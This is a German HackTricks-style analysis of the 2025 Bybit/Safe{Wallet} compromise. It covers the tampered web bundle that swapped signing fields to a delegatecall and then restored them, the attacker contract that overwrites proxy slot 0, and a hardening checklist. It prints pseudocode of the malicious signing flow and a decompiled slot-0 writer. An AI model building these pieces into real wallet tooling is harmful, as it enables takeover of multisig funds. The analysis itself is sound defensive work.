# <span class="translation-source-anchor" id="web3-signing-workflow-compromise--safe-delegatecall-proxy-takeover"></span>Kompromittierung des Web3-Signaturablaufs und Übernahme eines Safe-Delegatecall-Proxys

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Bei einer Diebstahlserie aus Cold Wallets wurde eine **Kompromittierung der Lieferkette der Safe{Wallet}-Weboberfläche** mit einem **On-Chain-Delegatecall-Mechanismus kombiniert, der den Implementierungszeiger eines Proxys (Slot 0) überschrieb**. Die wichtigsten Erkenntnisse:

- Kann eine dApp Code in den Signaturprozess einschleusen, kann sie einen Unterzeichner dazu bringen, eine gültige **EIP-712-Signatur über vom Angreifer gewählte Felder** zu erzeugen und gleichzeitig die ursprünglichen UI-Daten wiederherzustellen, sodass andere Unterzeichner nichts davon bemerken.<sup>[[1]](#references)[[3]](#references)[[4]](#references)</sup>
- Safe-Proxys speichern `masterCopy` (Implementierung) in **Speicher-Slot 0**. Ein Delegatecall an einen Vertrag, der in Slot 0 schreibt, „aktualisiert“ den Safe effektiv auf die Logik des Angreifers und verschafft ihm die vollständige Kontrolle über das Wallet.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="off-chain-targeted-signing-mutation-in-safewallet"></span>Off-Chain: Gezielte Manipulation von Signaturen in Safe{Wallet}

Ein manipuliertes Safe-Bundle (`_app-*.js`) griff gezielt bestimmte Safe- und Unterzeichneradressen an. Die eingeschleuste Logik wurde unmittelbar vor dem Signaturaufruf ausgeführt:<sup>[[1]](#references)[[3]](#references)</sup>

```javascript
// Pseudocode of the malicious flow
orig = structuredClone(tx.data);
if (isVictimSafe && isVictimSigner && tx.data.operation === 0) {
  tx.data.to = attackerContract;
  tx.data.data = "0xa9059cbb...";      // ERC-20 transfer selector
  tx.data.operation = 1;                 // delegatecall
  tx.data.value = 0;
  tx.data.safeTxGas = 45746;
  const sig = await sdk.signTransaction(tx, safeVersion);
  sig.data = orig;                       // restore original before submission
  tx.data = orig;
  return sig;
}
```

### <span class="translation-source-anchor" id="attack-properties"></span>Eigenschaften des Angriffs
- **Kontextabhängig**: Hartcodierte Zulassungslisten für die betroffenen Safes und Unterzeichner verhinderten unnötige Auffälligkeit und verringerten das Entdeckungsrisiko.<sup>[[1]](#references)[[3]](#references)</sup>
- **Manipulation im letzten Moment**: Felder (`to`, `data`, `operation`, Gas) wurden unmittelbar vor `signTransaction` überschrieben und anschließend zurückgesetzt. Dadurch wirkten die Vorschlagsdaten in der UI unbedenklich, während die Signaturen zum Payload des Angreifers passten.<sup>[[3]](#references)</sup>
- **Intransparenz von EIP-712**: Wallets zeigten strukturierte Daten an, dekodierten aber weder verschachtelte Calldata noch hoben sie `operation = delegatecall` hervor. So wurde die manipulierte Nachricht effektiv blind signiert.<sup>[[3]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="gateway-validation-relevance"></span>Relevanz der Gateway-Validierung
Safe-Vorschläge werden an das **Safe Client Gateway** übermittelt.<sup>[[5]](#references)</sup> Vor der Einführung strengerer Prüfungen konnte das Gateway einen Vorschlag annehmen, bei dem `safeTxHash` und Signatur anderen Feldern entsprachen als dem JSON-Body, sofern die UI sie nach der Signatur umschrieb. Seit dem Vorfall weist das Gateway Vorschläge zurück, deren Hash oder Signatur nicht mit der übermittelten Transaktion übereinstimmt.<sup>[[3]](#references)</sup> Eine ähnliche serverseitige Hash-Prüfung sollte für jede API zur Orchestrierung von Signaturen vorgeschrieben sein.

### <span class="translation-source-anchor" id="2025-bybitsafe-incident-highlights"></span>Erkenntnisse aus dem Bybit-/Safe-Vorfall von 2025
- Beim Abfluss von rund 401.000 ETH aus der Bybit-Cold-Wallet am 21. Februar 2025 kam dasselbe Muster erneut zum Einsatz: Ein kompromittiertes Safe-S3-Bundle wurde nur bei Bybit-Unterzeichnern aktiv und änderte `operation=0` zu `1`. Dabei wurde `to` auf einen zuvor bereitgestellten Angreifervertrag gesetzt, der in Slot 0 schreibt.<sup>[[1]](#references)[[3]](#references)</sup>
- Die im Wayback Machine-Cache gespeicherte Datei `_app-52c9031bfa03da47.js` zeigt, dass die Logik anhand des Bybit-Safes (`0x1db9…cf4`) und der Unterzeichneradressen ausgelöst wurde. Zwei Minuten nach der Ausführung wurde sie sofort durch ein unverändertes Bundle ersetzt – ganz wie beim Trick „manipulieren → signieren → wiederherstellen“.<sup>[[1]](#references)[[2]](#references)</sup>
- Der bösartige Vertrag (z. B. `0x9622…c7242`) enthielt einfache Funktionen `sweepETH/sweepERC20` sowie eine Funktion `transfer(address,uint256)`, die in den Implementierungs-Slot schreibt. Die Ausführung von `execTransaction(..., operation=1, to=contract, data=transfer(newImpl,0))` änderte die Proxy-Implementierung und verschaffte vollständige Kontrolle.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="on-chain-delegatecall-proxy-takeover-via-slot-collision"></span>On-Chain: Übernahme eines Delegatecall-Proxys durch Slot-Kollision

Safe-Proxys speichern `masterCopy` in **Speicher-Slot 0** und delegieren die gesamte Logik dorthin. Da Safe **`operation = 1` (Delegatecall)** unterstützt, kann jede signierte Transaktion auf einen beliebigen Vertrag verweisen und dessen Code im Speicherkontext des Proxys ausführen.<sup>[[3]](#references)</sup>

Ein Angreifervertrag ahmte die ERC-20-Funktion `transfer(address,uint256)` nach, schrieb stattdessen aber `_to` in Slot 0:<sup>[[1]](#references)[[3]](#references)</sup>

```solidity
// Decompiler view (storage slot 0 write)
uint256 stor0; // slot 0
function transfer(address _to, uint256 _value) external {
    stor0 = uint256(uint160(_to));
}
```

Ausführungspfad:<sup>[[1]](#references)[[3]](#references)</sup>
1. Die Opfer signieren `execTransaction` mit `operation = delegatecall`, `to = attackerContract` und `data = transfer(newImpl, 0)`.
2. Safe masterCopy validiert Signaturen über diese Parameter.
3. Der Proxy führt einen Delegatecall an `attackerContract` aus; der `transfer`-Funktionsrumpf schreibt in Slot 0.
4. Slot 0 (`masterCopy`) verweist nun auf von einem Angreifer kontrollierte Logik → **vollständige Übernahme der Wallet und Abzug der Gelder**.

### <span class="translation-source-anchor" id="guard--version-notes-post-incident-hardening"></span>Hinweise zu Schutzmechanismen und Versionen (nachträgliche Härtung)
- Transaktionsschutzmechanismen wurden in Safe v1.3.0 eingeführt und können vor der Ausführung alle Parameter von `execTransaction` prüfen; ein Schutzmechanismus kann `delegatecall` ablehnen oder Richtlinien für das Ziel und die Calldata durchsetzen. Bybit verwendete v1.1.1, in der dieser Hook noch nicht vorhanden war.<sup>[[2]](#references)[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hardening-checklist"></span>Checkliste für Erkennung und Härtung

- **Integrität der Benutzeroberfläche**: JS-Assets per Pinning/SRI absichern; Bundle-Unterschiede überwachen; die Signatur-Oberfläche als Teil der Vertrauensgrenze behandeln.
- **Validierung beim Signieren**: Hardware-Wallets mit **lesbarer EIP-712-Signierung**; `operation` explizit anzeigen und verschachtelte Calldata dekodieren. Signaturen ablehnen, wenn `operation = 1`, sofern dies nicht durch die Richtlinie erlaubt ist.<sup>[[3]](#references)</sup>
- **Hash-Prüfungen auf der Serverseite**: Gateways/Dienste, die Vorschläge weiterleiten, müssen `safeTxHash` neu berechnen und prüfen, ob die Signaturen mit den übermittelten Feldern übereinstimmen.<sup>[[3]](#references)</sup>
- **Richtlinien/Allowlisten**: Regeln zur Vorabprüfung von `to`, Selektoren und Asset-Typen festlegen und Delegatecalls untersagen, außer bei geprüften Abläufen. Vor der Übertragung vollständig signierter Transaktionen einen internen Richtliniendienst vorschalten.
- **Vertragsdesign**: In Multisig-/Treasury-Wallets keine beliebigen Delegatecalls ermöglichen, sofern dies nicht unbedingt erforderlich ist. Jeden Implementierungszeiger als Upgrade-Mechanismus behandeln: durch explizite Zugriffskontrollen schützen und Delegatecall-Ziele/Selektoren absichern; den Zeiger lediglich in einen anderen Slot zu verschieben, ist keine vollständige Abwehrmaßnahme.<sup>[[3]](#references)[[6]](#references)</sup>
- **Überwachung**: Bei Delegatecall-Ausführungen durch Wallets mit Treasury-Geldern sowie bei Vorschlägen alarmieren, die `operation` von üblichen `call`-Mustern abweichend ändern.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Forensische Analyse des Bybit-Safe-Exploits von AnChain.AI](https://www.anchain.ai/blog/bybit)
- [2] [Analyse der Kompromittierung des Safe-Bundles von Zero Hour Technology](https://www.panewslab.com/en/articles/7r34t0qk9a15)
- [3] [Eingehende technische Analyse des Bybit-Hacks (NCC Group)](https://www.nccgroup.com/research-blog/in-depth-technical-analysis-of-the-bybit-hack/)
- [4] [EIP-712](https://eips.ethereum.org/EIPS/eip-712)
- [5] [Sicheres Client-Gateway (GitHub)](https://github.com/safe-global/safe-client-gateway)
- [6] [Änderungsprotokoll von Safe Smart Account v1.3.0 (GitHub)](https://github.com/safe-fndn/safe-smart-account/blob/main/CHANGELOG.md)

{{#include ../../banners/hacktricks-training.md}}
